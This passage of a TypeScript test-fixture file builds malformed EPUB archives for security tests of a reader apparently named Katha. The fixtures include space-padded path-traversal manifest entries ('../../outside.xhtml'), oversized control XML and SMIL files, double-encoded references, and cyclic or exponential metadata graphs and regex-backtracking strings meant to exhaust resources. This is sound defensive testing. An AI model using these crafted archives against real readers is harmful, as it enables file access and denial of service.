  const opfWithSpacedAbsolute = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
    <item id="evil" href=" /nonexistent.xhtml " media-type="application/xhtml+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  return buildZipBuffer(buildMinimalEpubEntries(chapter, { contentOpf: opfWithSpacedAbsolute }));
}

/**
 * SEC-04 fixture: EPUB archive whose OPF manifest items use leading- or trailing-space-padded
 * parent-directory traversal (`" ../../outside.xhtml"` and `"../.. "`) to evade untrimmed
 * segment splitting while WHATWG URL resolution strips leading and trailing ASCII spaces.
 */
export function createSpacePaddedOpfTraversalEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Space-padded OPF manifest traversal.</p>');
  const opfWithSpacedTraversal = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
    <item id="evil-lead" href=" ../../outside.xhtml" media-type="application/xhtml+xml"/>
    <item id="evil-trail" href="../.. " media-type="application/xhtml+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  return buildZipBuffer(buildMinimalEpubEntries(chapter, { contentOpf: opfWithSpacedTraversal }));
}

/**
 * SEC-03 fixture: EPUB archive whose OPF package document exceeds ARCHIVE_LIMITS.maxControlXmlBytes
 * (2 MiB) while staying below the 100:1 compression ratio (stored 1:1) and 50 MiB entry limit.
 */
export function createOversizedOpfEpub(
  targetOpfBytes = ARCHIVE_LIMITS.maxControlXmlBytes + 64 * 1024,
): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Oversized OPF control XML fixture.</p>');
  const prefix = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Oversized OPF Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <!-- `;
  const suffix = ` -->
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  const padLength = Math.max(0, targetOpfBytes - Buffer.byteLength(prefix, 'utf8') - Buffer.byteLength(suffix, 'utf8'));
  const oversizedOpf = prefix + 'x'.repeat(padLength) + suffix;
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: oversizedOpf, method: ZIP_METHOD_STORE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_DEFLATE },
  ]);
}

function buildOversizedNavXhtml(targetBytes: number): string {
  const prefix = `<?xml version="1.0" encoding="UTF-8"?>
<html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops" lang="en">
  <head><title>Navigation</title></head>
  <body>
    <!-- `;
  const suffix = ` -->
    <nav epub:type="toc">
      <h1>Contents</h1>
      <ol><li><a href="chapter1.xhtml">Chapter 1</a></li></ol>
    </nav>
  </body>
</html>
`;
  const padLength = Math.max(0, targetBytes - Buffer.byteLength(prefix, 'utf8') - Buffer.byteLength(suffix, 'utf8'));
  return prefix + 'n'.repeat(padLength) + suffix;
}

function buildOversizedNcxXml(targetBytes: number): string {
  const prefix = `<?xml version="1.0" encoding="UTF-8"?>
<ncx xmlns="http://www.daisy.org/z3986/2005/ncx/" version="2005-1">
  <head><meta name="dtb:uid" content="urn:uuid:00000000-0000-4000-8000-000000000001"/></head>
  <docTitle><text>Katha Oversized NCX Fixture</text></docTitle>
  <!-- `;
  const suffix = ` -->
  <navMap>
    <navPoint id="np1" playOrder="1">
      <navLabel><text>Chapter 1</text></navLabel>
      <content src="chapter1.xhtml"/>
    </navPoint>
  </navMap>
</ncx>
`;
  const padLength = Math.max(0, targetBytes - Buffer.byteLength(prefix, 'utf8') - Buffer.byteLength(suffix, 'utf8'));
  return prefix + 'c'.repeat(padLength) + suffix;
}

/**
 * SEC-03 fixture: EPUB archive whose oversized nav document (> 2 MiB) is referenced with a
 * `?query` string (`nav.xhtml?x=1`), exploiting parsers that fail to strip query parameters.
 */
export function createOversizedQueryNavEpub(
  targetNavBytes = ARCHIVE_LIMITS.maxControlXmlBytes + 64 * 1024,
): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Oversized query-string nav control XML fixture.</p>');
  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Oversized Query Nav Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml?x=1" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: opf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: buildOversizedNavXhtml(targetNavBytes), method: ZIP_METHOD_STORE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_DEFLATE },
  ]);
}

/**
 * SEC-03 fixture: EPUB archive whose oversized nav document (`OEBPS/nav%201.xhtml`, > 2 MiB) is
 * referenced via double percent-encoding (`nav%25201.xhtml`), exploiting single-pass vs multi-pass
 * URI decoding differentials.
 */
export function createOversizedDoubleEncodedNavEpub(
  targetNavBytes = ARCHIVE_LIMITS.maxControlXmlBytes + 64 * 1024,
): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Oversized double-encoded nav control XML fixture.</p>');
  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Oversized Double-Encoded Nav Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav%25201.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: opf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav%201.xhtml', data: buildOversizedNavXhtml(targetNavBytes), method: ZIP_METHOD_STORE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_DEFLATE },
  ]);
}

/**
 * SEC-03 fixture: EPUB archive whose oversized NCX document (> 2 MiB) is referenced via
 * space-padded `spine/@toc` and `item/@id` (`" ncx "`) with non-NCX media-type.
 */
export function createOversizedPaddedSpineTocNcxEpub(
  targetNcxBytes = ARCHIVE_LIMITS.maxControlXmlBytes + 64 * 1024,
): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Oversized padded spine/@toc NCX fixture.</p>');
  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="2.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Oversized Padded Spine TOC Fixture</dc:title>
    <dc:language>en</dc:language>
  </metadata>
  <manifest>
    <item id=" ncx " href="toc.ncx" media-type="application/xml"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
  </manifest>
  <spine toc=" ncx ">
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: opf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/toc.ncx', data: buildOversizedNcxXml(targetNcxBytes), method: ZIP_METHOD_STORE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_DEFLATE },
  ]);
}

/**
 * SEC-03 fixture: EPUB archive whose oversized NCX document (> 2 MiB) is hidden behind a
 * decoy `<dc:spine toc="decoy"/>` element ahead of the real OPF `<spine toc="ncx">`.
 */
export function createOversizedShadowedSpineTocNcxEpub(
  targetNcxBytes = ARCHIVE_LIMITS.maxControlXmlBytes + 64 * 1024,
): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Oversized shadowed spine/@toc NCX fixture.</p>');
  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="2.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Oversized Shadowed Spine TOC Fixture</dc:title>
    <dc:language>en</dc:language>
    <dc:spine toc="decoy"/>
  </metadata>
  <manifest>
    <item id="ncx" href="toc.ncx" media-type="application/xml"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
  </manifest>
  <spine toc="ncx">
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: opf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/toc.ncx', data: buildOversizedNcxXml(targetNcxBytes), method: ZIP_METHOD_STORE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_DEFLATE },
  ]);
}

function buildOversizedSmilXml(targetBytes: number): string {
  const prefix = `<?xml version="1.0" encoding="UTF-8"?>
<smil xmlns="http://www.w3.org/ns/SMIL" version="3.0">
  <body>
    <!-- `;
  const suffix = ` -->
    <par id="p1">
      <text src="chapter1.xhtml#p1"/>
      <audio src="audio.mp3" clipBegin="0s" clipEnd="1s"/>
    </par>
  </body>
</smil>
`;
  const padLength = Math.max(0, targetBytes - Buffer.byteLength(prefix, 'utf8') - Buffer.byteLength(suffix, 'utf8'));
  return prefix + 's'.repeat(padLength) + suffix;
}

/**
 * SEC-03 fixture: EPUB archive whose `application/smil+xml` manifest entry exceeds
 * ARCHIVE_LIMITS.maxControlXmlBytes (2 MiB).
 */
export function createOversizedSmilMediaTypeEpub(
  targetSmilBytes = ARCHIVE_LIMITS.maxControlXmlBytes + 64 * 1024,
): Buffer {
  const chapter = wrapChapterXhtml('', '<p id="p1">Oversized application/smil+xml fixture.</p>');
  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Oversized SMIL Media Type Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
    <item id="mo1" href="chapter1.smil" media-type="application/smil+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: opf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.smil', data: buildOversizedSmilXml(targetSmilBytes), method: ZIP_METHOD_STORE },
  ]);
}

/**
 * SEC-03 fixture: EPUB archive whose `media-overlay`-referenced manifest entry exceeds
 * ARCHIVE_LIMITS.maxControlXmlBytes (2 MiB) despite carrying a spoofed non-SMIL media-type.
 */
export function createOversizedMediaOverlayRefEpub(
  targetSmilBytes = ARCHIVE_LIMITS.maxControlXmlBytes + 64 * 1024,
): Buffer {
  const chapter = wrapChapterXhtml('', '<p id="p1">Oversized media-overlay reference fixture.</p>');
  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Oversized Media Overlay Ref Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="mo1" href="overlay.dat" media-type="application/octet-stream"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml" media-overlay="mo1"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: opf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/overlay.dat', data: buildOversizedSmilXml(targetSmilBytes), method: ZIP_METHOD_STORE },
  ]);
}

/**
 * SEC-03 fixture: structurally valid EPUB 3 archive whose SMIL media overlay stays well
 * within ARCHIVE_LIMITS.maxControlXmlBytes (2 MiB) but contains an oversized `<text src>`
 * fragment designed to exhaust browser localStorage quota if persisted unbounded.
 */
export function createOversizedSmilFragmentEpub(fragmentLength = 64 * 1024): Buffer {
  const chapter = wrapChapterXhtml('', '<p id="p1">Oversized SMIL fragment fixture.</p>');
  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Oversized SMIL Fragment Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
    <meta property="media:duration" refines="#mo1">0:00:01</meta>
    <meta property="media:duration">0:00:01</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml" media-overlay="mo1"/>
    <item id="mo1" href="chapter1.smil" media-type="application/smil+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  const oversizedFragment = `frag-${'x'.repeat(Math.max(0, fragmentLength - 5))}`;
  const smil = `<?xml version="1.0" encoding="UTF-8"?>
<smil xmlns="http://www.w3.org/ns/SMIL" xmlns:epub="http://www.idpf.org/2007/ops" version="3.0">
  <body>
    <seq id="seq1" epub:textref="chapter1.xhtml">
      <par id="par1">
        <text src="chapter1.xhtml#${oversizedFragment}"/>
      </par>
    </seq>
  </body>
</smil>
`;
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: opf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.smil', data: smil, method: ZIP_METHOD_STORE },
  ]);
}

/**
 * SEC-03 fixture: EPUB archive whose OPF spine declares more than ARCHIVE_LIMITS.maxSpineItems
 * `<itemref>` elements in a compact OPF under ARCHIVE_LIMITS.maxControlXmlBytes and under 100:1 ratio.
 */
export function createExcessiveSpineItemsEpub(
  spineItemCount = ARCHIVE_LIMITS.maxSpineItems + 1,
): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Excessive OPF spine itemref count fixture.</p>');
  const itemrefs = '<itemref idref="ch1"/>'.repeat(spineItemCount);
  const excessiveSpineOpf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Excessive Spine Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
  </manifest>
  <spine>${itemrefs}</spine>
</package>
`;
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: excessiveSpineOpf, method: ZIP_METHOD_STORE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_DEFLATE },
  ]);
}

/**
 * SEC-03 fixture: structurally valid EPUB whose nav.xhtml stays under ARCHIVE_LIMITS.maxControlXmlBytes
 * while carrying excessive TOC nodes (> 2,000), deep nesting (> 16 levels), and an oversized label (> 256 chars).
 */
export function createUnboundedTocEpub(
  nodeCount = 2_050,
  nestingDepth = 24,
  oversizedLabelLength = 600,
): Buffer {
  const chapter = wrapChapterXhtml('', '<h1>Chapter 1</h1><p>Unbounded TOC normalization fixture.</p>');
  const parts: string[] = [];
  parts.push(`<li><a href="chapter1.xhtml#long">${'L'.repeat(oversizedLabelLength)}</a></li>`);

  let nested = '<a href="chapter1.xhtml#leaf">Deep Leaf</a>';
  for (let d = nestingDepth; d >= 1; d--) {
    nested = `<li><a href="chapter1.xhtml#d${d}">Level ${d}</a><ol>${nested}</ol></li>`;
  }
  parts.push(nested);

  for (let i = 0; i < nodeCount; i++) {
    parts.push(`<li><a href="chapter1.xhtml#n${i}">Entry ${i}</a></li>`);
  }

  const unboundedNav = `<?xml version="1.0" encoding="UTF-8"?>
<html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops" lang="en">
  <head><title>Navigation</title></head>
  <body>
    <nav epub:type="toc">
      <h1>Contents</h1>
      <ol>${parts.join('')}</ol>
    </nav>
  </body>
</html>
`;

  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: CONTENT_OPF, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: unboundedNav, method: ZIP_METHOD_STORE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_DEFLATE },
  ]);
}

/**
 * SEC-03 fixture: structurally valid EPUB whose OPF metadata contains cyclic `<meta refines>`
 * edges (both self-refining and mutual 2-node cycles) plus a `#null` refinement.
 */
export function createCyclicOpfRefinesEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<h1>Chapter 1</h1><p>Cyclic OPF metadata refines fixture.</p>');
  const cyclicOpf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title id="self-ref">Katha Cyclic Refines Fixture</dc:title>
    <dc:creator>Idless Author</dc:creator>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
    <meta id="self-ref" refines="#self-ref" property="title-type">main</meta>
    <meta id="cycle-a" property="belongs-to-collection">Cycle Series</meta>
    <meta id="cycle-b" refines="#cycle-a" property="collection-type">series</meta>
    <meta id="cycle-a" refines="#cycle-b" property="group-position">1</meta>
    <meta refines="#null" property="file-as">Should Not Match Missing Id</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;

  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: cyclicOpf, method: ZIP_METHOD_STORE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_DEFLATE },
  ]);
}

/**
 * SEC-03 fixture: structurally valid EPUB whose OPF metadata forms a duplicate-ID `<meta refines>`
 * DAG (2 elements per level across `levels` levels), triggering O(2^levels) recursion without memoization.
 */
export function createOpfRefinesDagEpub(levels = 18): Buffer {
  const chapter = wrapChapterXhtml('', '<h1>Chapter 1</h1><p>Duplicate-ID OPF refines DAG fixture.</p>');
  const metaLines: string[] = [];
  for (let level = 1; level <= levels; level++) {
    const target = `#dag-${level - 1}`;
    metaLines.push(`    <meta id="dag-${level}" refines="${target}" property="custom:branch-a">a-${level}</meta>`);
    metaLines.push(`    <meta id="dag-${level}" refines="${target}" property="custom:branch-b">b-${level}</meta>`);
  }
  const dagOpf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title id="dag-0">Katha OPF Refines DAG Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
${metaLines.join('\n')}
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;

  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: dagOpf, method: ZIP_METHOD_STORE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_DEFLATE },
  ]);
}

/**
 * SEC-03 fixture: structurally valid EPUB whose OPF `<package prefix="...">` attribute carries a
 * long malformed prefix string that triggers quadratic regex backtracking in unguarded parsers.
 */
export function createMalformedOpfPrefixEpub(repetitions = 4_000): Buffer {
  const chapter = wrapChapterXhtml('', '<h1>Chapter 1</h1><p>Long malformed OPF prefix fixture.</p>');
  const malformedPrefix = 'a: '.repeat(repetitions);
  const prefixOpf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid" prefix="${malformedPrefix}">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Malformed OPF Prefix Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;

  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: prefixOpf, method: ZIP_METHOD_STORE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_DEFLATE },
  ]);
}

/**
 * SEC-02 fixture: `rendition:flow = scrolled-continuous` EPUB (rendered by `FoliateRoll`)
 * whose chapter contains an external `https://` link above the fold and an offscreen
 * `<img loading="lazy">` far below the viewport to expose any race between iframe mount,
 * `waitForDocumentImages`, and `load` / `attachChapterLinkHandler` attachment.
 */
export function createRollLazyImageExternalLinkEpub(): Buffer {
  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000099</dc:identifier>
    <dc:title>Roll Lazy Image Link Race Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
    <meta property="rendition:flow">scrolled-continuous</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
    <item id="ch2" href="chapter2.xhtml" media-type="application/xhtml+xml"/>
    <item id="pixel" href="pixel.png" media-type="image/png"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
    <itemref idref="ch2"/>
  </spine>
</package>
`;

  const nav = `<?xml version="1.0" encoding="UTF-8"?>
<html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops" lang="en">
  <head><title>Navigation</title></head>
  <body>
    <nav epub:type="toc">
      <h1>Contents</h1>
      <ol>
        <li><a href="chapter1.xhtml">Chapter 1</a></li>
        <li><a href="chapter2.xhtml">Chapter 2</a></li>
      </ol>
    </nav>
  </body>
</html>
`;

  const ch1 = wrapChapterXhtml(
    '',
    '<h1>Chapter 1</h1><p>Opening section in scrolled-continuous mode.</p>',
  );

  const ch2 = `<?xml version="1.0" encoding="UTF-8"?>
<html xmlns="http://www.w3.org/1999/xhtml" lang="en">
  <head>
    <title>Chapter 2</title>
    <style>
      .lazy-spacer { height: 5000px; }
    </style>
  </head>
  <body>
